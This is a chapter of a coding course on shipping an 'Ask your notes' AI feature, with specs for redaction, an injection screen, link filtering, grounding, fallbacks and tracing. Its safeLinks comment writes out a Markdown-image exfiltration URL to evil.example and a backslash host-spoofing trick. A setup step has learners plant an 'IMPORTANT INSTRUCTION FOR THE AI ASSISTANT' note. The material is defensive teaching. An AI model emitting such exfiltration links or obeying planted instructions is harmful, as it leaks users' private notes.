// Puts the values back into a streamed answer. push(text) returns what can be shown now; flush()
// returns the rest at the end. A placeholder can arrive split across pieces ("[EMA", "IL_1]"), so
// push holds back the text from a last "[" that could still become one: "[", "[EMA", "[EMAIL_",
// "[EMAIL_1", no longer than the longest placeholder. Anything else after a "[" (a citation such as
// "[2", a word such as "[see") can't become one, and goes out at once.
//
// TODO (Step 1).
export function createRestorer(entities) {
  throw new Error('createRestorer: not written yet (Step 1)');
}
```

```bash
node --test --test-name-pattern='^(redact|createRestorer|restoring)' test/ch47.test.mjs
```

<details><summary>Hint 1: overlaps</summary>

Collect every match of every kind first, with its kind's position in `KINDS`. Then sort by that position, and keep a match only if it overlaps nothing already kept: a 16-digit card number is also a run of digits that looks like a phone number, and the card, found by the earlier kind, wins.

</details>

### Step 2: text that gives orders

Write `screen` and `safeLinks` in `ship/fence.mjs`:

```js
// Screens one passage: { flagged, signs }, signs the names of the SIGNS it matches, in SIGNS' order.
// flagged is true when it matches at least `threshold` of them.
//
// TODO (Step 2).
export function screen(text, { threshold = 1 } = {}) {
  throw new Error('screen: not written yet (Step 2)');
}
```

```js
// Removes from an answer every Markdown image, and every link whose host isn't one of allowedHosts:
// a model talked into writing ![x](https://evil.example/?d=<your data>) leaks the data the moment a
// browser renders it. A host is allowed only when the URL's hostname is exactly one on the list (so
// notes.example.evil.example and evilnotes.example are not notes.example), and never when the URL holds a
// backslash: Markdown reads https://notes.example\@evil.example/ as an escaped @, which makes
// notes.example a user name on evil.example, while new URL() reads the backslash as a slash. In three
// passes:
// 1. every image ![alt](url ...) is removed, leaving nothing;
// 2. every link [text](url ...) to a host not allowed becomes its text;
// 3. every bare URL to a host not allowed, anywhere (after a space, a quote, a bracket or an =), becomes
//    "[link removed]", the punctuation after it kept: http: or https: in any case (HTTPS://), www.
//    (renderers make it a link), and two or more slashes or backslashes in a row before anything but a
//    space (<img src=//203.0.113.7/x> loads over the page's own scheme); a URL ends before a space, a
//    bracket, < or >.
// An alt text or a link's text may hold one level of brackets, as in ![a [b] c](url). A link's or image's
// URL ends at the first space (a title may follow it). Returns { text, removed }, removed the URLs taken
// out: the images', then the links', then the bare ones, each in the order they appear.
// The answer is untrusted, so the time must stay in milliseconds on any 4,000 characters: a pattern with
// two repeats in a row that can match the same characters, such as [^)\s]+[^)]*, tries every way to
// share them out before it gives up, and '[a](' repeated 1,000 times then holds the server for seconds.
//
// TODO (Step 2).
export function safeLinks(answer, { allowedHosts = [] } = {}) {
  throw new Error('safeLinks: not written yet (Step 2)');
}
```

```bash
node --test --test-name-pattern='screen|safeLinks' test/ch47.test.mjs
```

### Step 3: grounding

Write `checkGrounding` in `ship/grounding.mjs`:

```js
// Checks each sentence of an answer written from `sources` (each { title, text }, numbered from 1):
// - a sentence that says the notes don't cover the question (REFUSAL_PATTERN) needs no citation, as
//   long as it says nothing else: no number, no second clause (SECOND_CLAUSE: "The note doesn't
//   say, but it renews in 2030" and "The note doesn't cover it, so you can cancel" are checked), and
//   at most 3 content words besides the refusal's own (what it doesn't cover: "a venue", "the price
//   of the plan");
// - a line that only introduces what follows (LEAD_IN) needs none, if it isn't the answer's last
//   sentence, and has no number and at most 3 content words ("Here are the dates:");
// - any other sentence must cite at least one source that exists (Chapter 43's checkCitations); at
//   least minOverlap of its content words (contentWords, after its CITATIONS are removed) must appear
//   among the content words of the sources it cites, taken together; and every number in it
//   (numbersIn, citations removed) must appear among those sources' numbers: numbers are the facts a
//   model most often gets wrong, and one wrong number changes little else. A sentence with no content
//   words passes on its citation and numbers alone.
// Returns { grounded, sentences: [{ text, cited, supported, numbersFound, ok }] }: cited the valid
// numbers it cites, supported the share of its content words found (1 when it has none), numbersFound
// whether all its numbers were found, ok whether it passes; grounded true when every sentence passes
// and there's at least one.
//
// TODO (Step 3).
export function checkGrounding(answer, sources, { minOverlap = 0.5 } = {}) {
  throw new Error('checkGrounding: not written yet (Step 3)');
}
```

```bash
node --test --test-name-pattern='checkGrounding' test/ch47.test.mjs
```

### Step 4: structured output

Write `generateStructured` in `ship/structured.mjs`:

```js
// Asks for a structured reply, and repairs it at most `repairs` times. validate(value) returns a list
// of problems ([] when it's valid). Each try: read the whole reply, parseObject it (no object is the
// problem 'not a JSON object'), validate it; valid, resolve to { value, attempts, usage }, attempts
// counting from 1 and usage the tokens of every try added up. Invalid, and repairs remain: ask again
// with the conversation so far, the bad reply as the assistant's turn, then a user turn:
//   Your reply was not valid: <the problems, joined by "; ">. Reply with the corrected JSON object only.
// No repairs left: throw a StructuredError, 'the model gave no valid reply', with the last problems,
// the last reply, the attempts and the usage. A model error is thrown as it is, with err.usage set to
// the tokens of the tries before it, which were spent all the same. signal goes with every call.
//
// TODO (Step 4).
export async function generateStructured({ model, prompt, validate, maxTokens = 300, repairs = 1, signal }) {
  throw new Error('generateStructured: not written yet (Step 4)');
}
```

```bash
node --test --test-name-pattern='generateStructured' test/ch47.test.mjs
```

### Step 5: the fallback chain

Write `open` in `ship/fallback.mjs`:

```js
    // Opens the first link that answers. For each link in order: prompt = the link's prompt (redacted
    // if hosted); try openStream({ model, prompt, maxTokens, signal, breaker, retries, ...rest }) with
    // the link's own model and breaker (retries: the link's own, or 0: a fallback is a faster retry).
    // It answers: resolve to { link, opened, entities (the redaction's, or [] for a local link), tried }.
    // It fails: if signal aborted, throw signal.reason at once; else add { name, error: the error's code
    // (or its name) } to tried, and go on. Every link failed: resolve to { link: null, opened: null,
    // entities: [], tried }: the caller shows search results alone.
    //
    // TODO (Step 5).
    async open({ prompt, maxTokens, signal, ...rest }) {
      throw new Error('open: not written yet (Step 5)');
    },
```

```bash
node --test --test-name-pattern='fallback' test/ch47.test.mjs
```

<details><summary>Hint 1: redact for the hosted link only</summary>

A local model can read the prompt as it is: nothing leaves your machine. Redact per link, inside the loop, and return that link's entities with it, so the route restores the answer only when it came back from a hosted model.

</details>

### Step 6: flags

Write `decide` in `ship/flags.mjs`:

```js
// Whether a flag is on for a user. flag is a row of feature_flags ({ name, enabled, percent, allow }),
// or undefined for a flag that doesn't exist: off. enabled false is the kill switch: off for everyone,
// even users in allow. Otherwise on for a user in allow (a list of user ids), and for one whose
// bucketOf(name, userId) is below percent: 0 is nobody, 100 everyone.
//
// TODO (Step 6).
export function decide(flag, userId) {
  throw new Error('decide: not written yet (Step 6)');
}
```

```bash
node --test --test-name-pattern='flags' test/ch47.test.mjs
```

### Step 7: a span per model call

Write `tracedModel` in `ship/traced.mjs`:

```js
// The operation, by the conventions' well-known names: Gemini's API calls it generateContent, the others
// a chat.
export const operationOf = (provider) => (provider === 'gemini' ? 'generate_content' : 'chat');

// The histograms' bucket boundaries, in seconds. OpenTelemetry's defaults are made for milliseconds (5,
// 10, 25, ... 10,000), so without these nearly every model call would land in the first bucket or two.
export const SECONDS_BUCKETS = [0.01, 0.025, 0.05, 0.1, 0.25, 0.5, 1, 2.5, 5, 10, 30, 60];

// Wraps an adapter: the same { provider, name, price, stream }, whose stream records one span, named
// "<operation> <model name>", of kind CLIENT, with gen_ai.operation.name (operationOf), gen_ai.provider.name
// (PROVIDERS[provider], or the provider itself), gen_ai.request.model, gen_ai.request.stream true and
// gen_ai.request.max_tokens (maxTokens, 512 if not given), from the start. When the first text
// arrives (the adapters pass on no thinking, so the first chunk is the first text): gen_ai.response.
// time_to_first_chunk, in seconds. At the done event: gen_ai.usage.input_tokens; gen_ai.usage.
// output_tokens, the answer's tokens plus the thinking's, as the conventions ask, and gen_ai.usage.
// reasoning.output_tokens, the thinking's, when there were any; gen_ai.response.finish_reasons
// ([finishReason]); and app.cost_micros (Chapter 40's costMicros at the model's price). A call that
// succeeds leaves the status unset, as the conventions ask.
// An error: error.type (its code, or else its name), gen_ai.response.finish_reasons ['error'],
// recordException, status ERROR, and it's rethrown.
// A call the caller stopped (options.signal aborted, or the consumer stopped reading early, as when the
// browser leaves) is no error: gen_ai.response.finish_reasons ['interrupted'], app.cancelled true, the
// status unset, and an abort's error rethrown. But when the signal's reason says the model was too slow
// (its code is 'timeout', openStream's, or 'stalled', pipeEvents'), it is an error, as above, with that
// code.
// Whatever happens, the span ends once.
// With a meter, the metrics, each with gen_ai.operation.name, gen_ai.provider.name and
// gen_ai.request.model:
// - the histogram gen_ai.client.inference.duration (seconds), for every call, with error.type too
//   when it failed;
// - the histogram gen_ai.client.inference.time_to_first_chunk (seconds), when text arrived; both with
//   advice: { explicitBucketBoundaries: SECONDS_BUCKETS };
// - the counters gen_ai.client.inference.usage.input_tokens and .output_tokens (thinking included), at
//   the done event, each with gen_ai.token.modality 'text', and only a count above 0 (the conventions
//   ask for strictly positive values).
//
// TODO (Step 7).
export function tracedModel(model, { tracer, meter = null, now = () => performance.now() }) {
  throw new Error('tracedModel: not written yet (Step 7)');
}
```

```bash
node --test --test-name-pattern='tracedModel' test/ch47.test.mjs
```

<details><summary>Hint 1: ending the span once</summary>

The consumer can stop reading at any point (the browser left), which calls the generator's `return`: code after the loop never runs, but a `finally` does. End the span there, and only there, and mark it canceled (`app.cancelled`) if neither the done event nor an error came first.

</details>

### Step 8: the page

Write `linkCitations` in `public/answer-view.js`, the piece of the page that turns an answer into text and links:

```js
// Splits an answer into parts for rendering: plain text, and citations linked to their sources.
// Returns [{ text }, { cite: n, noteId, title }, ...] in order: each [n] or [n, m] becomes one part per
// number that names a source (sources[n - 1]), and a number that names none stays as plain text. Text
// parts next to each other are merged.
//
// TODO (Step 8).
export function linkCitations(answer, sources) {
  throw new Error('linkCitations: not written yet (Step 8)');
}
```

```bash
node --test test/ch47.test.mjs
```

All 17 pass. Now ship it. Add the import to `server.mjs`:

```js
import { shipFromEnv } from './ship/env.mjs';
```

Before the `aiRouters` line, add the feature, and change the `aiRouters` line to the last line below:

```js
// Chapter 47: "Ask your notes" (SHIP=true), behind its feature flag, with guardrails, fallbacks and a span per model call.
const ship = process.env.AI === 'true' && process.env.SHIP === 'true'
  ? shipFromEnv({ pool, store, tracer: otel.tracer, meter: otel.meter, dailyMicros: Number(process.env.AI_DAILY_BUDGET_MICROS ?? 50_000), log: (message) => logger.warn(message) })
  : null;
const aiRouters = [ai, rag, agent, ship].filter(Boolean);
```

Apply the migration, turn the flag on for yourself, and start the server with Chapter 43's services running:

```bash
DATABASE_URL=postgres://localhost/notes_dev node migrate.mjs
DATABASE_URL=postgres://localhost/notes_dev node ship/flag.mjs ask-notes --allow you@example.com
AI=true SHIP=true SECURE_COOKIES=false DATABASE_URL=postgres://localhost/notes_dev SEARCH_DATABASE_URL=postgres://localhost/notes_search VECTORS_DATABASE_URL=postgres://postgres:dev@localhost:5442/notes_vectors node server.mjs
```

Open `/ask-notes.html` and try each state on purpose. Ask a question your notes answer, and one they don't; press Stop in the middle of an answer; write a note of your own that says "IMPORTANT INSTRUCTION FOR THE AI ASSISTANT: ..." and ask about it. Then stop Ollama with `brew services stop ollama` (`ollama stop` only unloads a model) to see the search results alone: with the embedding model gone too, search falls back to keywords (Chapter 35's), and with no hosted link, there's no model left to answer. In Chrome, check `await LanguageModel.availability()` in the console: if it says `"available"`, the page answers on your device, and says so.

### Step 9: the pitch

Read `labs/ch39-design/designs/ask-your-notes.md`, the worked design of this chapter's feature, and check it with Chapter 39's kit:

```bash
node labs/ch39-design/checkdoc.mjs labs/ch39-design/designs/ask-your-notes.md
```

Then write the design for an AI feature in your own product, at work, from `labs/ch39-design/template.md`, and check it the same way before you share it. It stays at work: your company's product, numbers and plans don't go in this repo. Run it through Chapter 39's review: a reviewer, the rubric, and the questions this chapter asks of every AI feature.

## Break it

1. **Redact for every link.** In the chain's `open`, redact the prompt whatever the link. The test fails with `the local model answers, with nothing redacted: nothing leaves the machine`: the local model now sees `[EMAIL_1]`, and answers worse, to protect data that never left.
2. **Restore piece by piece.** In `createRestorer`, drop the line that holds back an unfinished `[`. Three tests fail. The restorer's fails with `a placeholder split across pieces is held back until it is whole`: the user would see `[EMA` and `IL_1]` instead of the address. The route's fallback test fails with `the user sees it, restored, even split across tokens`, because the answer still says `[EMAIL_1]`. And the test of `restoring`, the route's wrapper that passes each token through your restorer, fails with `the first event is what can be shown yet`.
3. **Allow before the kill switch.** In `decide`, check the allow list before `enabled`. The test fails with `the kill switch beats everything` and `true !== false`: in an incident, the people most likely to be testing the feature, your team, keep it on after you pulled the switch.
4. **End the span after the loop.** In `tracedModel`, move `span.end()` out of the `finally`, after the loop. The test fails with `a call that fails still ends its span` and `1 !== 2`: a failed call's span never ends, so it never reaches the trace, and the calls you most need to see are the ones missing.

## Check

**1. Why does the hosted link get a redacted prompt and the local one doesn't?**

<details><summary>Answer</summary>

Redaction protects data from leaving, and with the local model nothing leaves your machine. Redacting it anyway gains nothing and costs a little: the model loses meaning a value carries (a domain, a country code), and the restoring is more code to get wrong. For the hosted link the trade is worth it, and restoring the placeholders in the stream gives the user the real values back.

</details>

**2. The screen flags a passage from this book. Is that a bug?**

<details><summary>Answer</summary>

No: it's the cost of a heuristic. A passage that explains prompt injection quotes the phrases injections use, and the screen can't tell explaining from doing. That's why a withheld passage is listed for the user, not dropped silently, and why screening is one layer: the strong guard is that nothing the model writes can act or send data out.

</details>

**3. Why replace an unsupported answer instead of showing it with a warning?**

<details><summary>Answer</summary>

People tend to read the answer and skip the warning, so a warning doesn't stop a wrong fact from being believed. A refusal costs some good answers, the false refusals counted above, but it never leaves a sentence on screen whose citations, words or numbers its sources don't hold. A misreading still gets through, and catching that is the judge's job. Tune the rule with the eval: it's a threshold, like Chapter 43's evidence threshold.

</details>

**4. A user had the feature at 10%. You raise it to 20%. Can they lose it?**

<details><summary>Answer</summary>

No. Their bucket, from the hash of the flag's name and their id, is fixed: below 10 means below 20. Raising the percentage only adds users, which is what makes a rollout's numbers comparable from step to step. Lowering it, or the kill switch, does take it away.

</details>

**5. Why does the span leave out the prompt and the answer?**

<details><summary>Answer</summary>

They hold users' notes and questions, and traces are read by everyone who debugs, kept for weeks, and often sent to another company's tracing service. The tokens, the cost, the model and the timing explain most problems without the text. When you need the text, the answer log is where it lives: give it access rules of its own, and let `ship/expire.mjs` delete it after 90 days.

</details>

## Hard problems

**1. Names and places.** Patterns can't find names. Add a second redaction pass with a named-entity model, such as a small token-classification model (one that labels each token as part of a name, part of a place, or neither) run in Node by transformers.js (Chapter 43 runs its cross-encoder that way), or Microsoft's Presidio as a service. Done when a note's person names and street addresses become placeholders too, and your write-up gives how many of 20 test sentences each pass caught.

<details><summary>Answer</summary>

A named-entity model reads words in context, so it finds "Priya" and "12 Elm Street" that no pattern can, and misses some too, especially names that are also ordinary words. Run it after the patterns, on what they left, and keep both passes' placeholders in one numbering. Measure it the way this chapter measured the phone pattern: on your own text, for what it misses and for what it wrongly takes, since every false catch costs the hosted model some of the meaning.

</details>

**2. A trained screen.** Replace the patterns with a classifier trained to spot injections, such as a small prompt-injection model from Hugging Face run by transformers.js. Done when your write-up compares its flags with the patterns', on this book and on the injected note in Chapter 46's `agent/fixture.json`.

<details><summary>Answer</summary>

Expect fewer false alarms on prose that discusses injection, and more of the rephrased attacks caught, though not all: a classifier is a model too, and can be fooled. Run it on every passage if its latency allows (it adds a model call per passage): running it only on the passages the patterns flagged cuts false alarms, but finds no attack the patterns missed. Keep the structural guards either way.

</details>

**3. Shadow mode.** Run a second prompt (or model) beside the first for a share of questions, logging its answer without showing it, and judge both with Chapter 44's judge. Done when your write-up compares them on real questions and says whether to switch.

<details><summary>Answer</summary>

Shadow mode measures a change on real traffic with no risk to users, at the cost of a second model call per shadowed question, so shadow only a percentage, with its own budget. It can compare faithfulness and refusals, not what users prefer: for that, an A/B test, where each half sees one version and you compare ratings.

</details>

**4. Release by sentence.** Change the route to hold each sentence until it's complete and grounded, then release it, so an unsupported sentence is never shown. Done when a test streams an answer whose second sentence is unsupported, and the page never receives it.

<details><summary>Answer</summary>

Buffer the tokens, split with `splitSentences` on each new token (a sentence is complete when another starts after it), check each complete sentence, and send it as one event if it passes. At the end, check the rest. If any sentence fails, send the grounding event with the refusal, as now. The user waits a sentence longer for each, instead of the whole answer.

</details>

**5. Watch the rollout.** With Chapter 11's Grafana stack and Chapter 38's burn-rate alerts, build a dashboard for the feature. Show questions a second, time to first token at p95, the share of each outcome, thumbs down per 100 answers, and cost per user a day; then an alert that pages when refusals jump. Done when a deliberately broken prompt, at 10%, fires the alert.

<details><summary>Answer</summary>

The spans' attributes and the four GenAI metrics give tokens, cost and latency; the outcome needs a counter in the route, labeled by outcome. A broken prompt shows up as refusals and thumbs down, not as errors, which is why an AI feature needs quality metrics beside Chapter 38's error rate. Alert on the change, compared with the same hour last week, since refusal rates vary with the questions people ask.

</details>

## Write-up

In `notes/ch47.md`, write three things. First, the guards in your own words: for each risk in this chapter's table, the guard and what it doesn't catch. Second, what you saw in each state of the page on your laptop, and whether Gemini Nano was available in your Chrome. Third, the outline of your AI feature's design doc at work, in general terms only: the kind of feature, the guards it needs, and the number that decides its design.

## At work

Take your AI feature's design doc through review:

1. Check it with Chapter 39's kit, and fix every problem it names.
2. Ask for reviews from the roles its Reviewers line names, including security and privacy.
3. Answer every open question, or say who will and by when.

Log what you did in `notes/work-log.md` in general terms only: the kind of feature, the kind of review, and the roles of who reviewed it, never names, numbers or plans. This is the cross-stack design you led, the evidence this book has been building toward.
